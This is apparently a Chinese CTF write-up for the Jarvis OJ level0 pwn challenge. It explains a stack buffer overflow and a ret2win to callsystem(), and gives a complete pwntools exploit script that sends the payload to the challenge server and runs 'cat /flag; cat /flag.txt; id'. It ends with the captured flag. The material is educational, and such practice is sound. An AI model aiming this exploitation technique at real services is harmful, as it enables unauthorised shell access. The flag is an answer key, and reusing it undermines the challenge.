---
title: 'jarvisoj_level0 题解'
date: 2026-12-06 19:48:14
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2text
  - ret2win
categories:
  - - CTF题解
    - Pwn
---

# jarvisoj_level0 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | Jarvis OJ（level0） |
| Arch | `amd64-64-little` |
| RELRO | `No RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No` |
| libc | Ubuntu GLIBC 2.23-0ubuntu3 |
| 远端 | `c7c6650bf0eb266f798b96ec.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 调用 `vulnerable_function()`，后者 `char buf[128]`（rbp-0x80）配一个 `read(0, buf, 0x200)`，可溢出。

程序自带 `callsystem()`：`system("/bin/sh")`，地址 `0x400596`。现成的 win，不需要泄漏。

## 0x02 利用

偏移：`0x80`（buf）+ `8`（saved rbp）= **0x88**。

链条：`b'A' * 0x88 + p64(0x400596)`。实测直接跳就行，不需要额外 `ret` 补对齐，`read` 返回路径的对齐恰好合适。

时序要留意：`read` 只读一次，payload 发完要等它返回、shell 起来再发命令，否则命令会被同一个 `read` 吞掉。

远端 `/flag` 和 `/flag.txt` 指向同一内容，两个都打印出了 flag。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './jarvisoj_level0'
e = ELF('./jarvisoj_level0')
libc = e.libc
# libc = ELF('')
host = "c7c6650bf0eb266f798b96ec.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./jarvisoj_level0')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    OFFSET = 0x88      # buf[128] + saved rbp(8)
    WIN = 0x400596     # callsystem(): system("/bin/sh")

    sa(b'Hello, World\n', b'A' * OFFSET + p64(WIN))
    sleep(0.5)         # read() 只读一次，等它返回、shell 起来再发命令
    sl(b'cat /flag; cat /flag.txt; id')
    print(io.recvall(timeout=5).decode('latin-1', 'ignore'))


if __name__ == '__main__':
    main()
```

## 0x04 Flag

```
CTF2{1e1d2ad1-9152-4424-9276-2df96d8d201c}
```
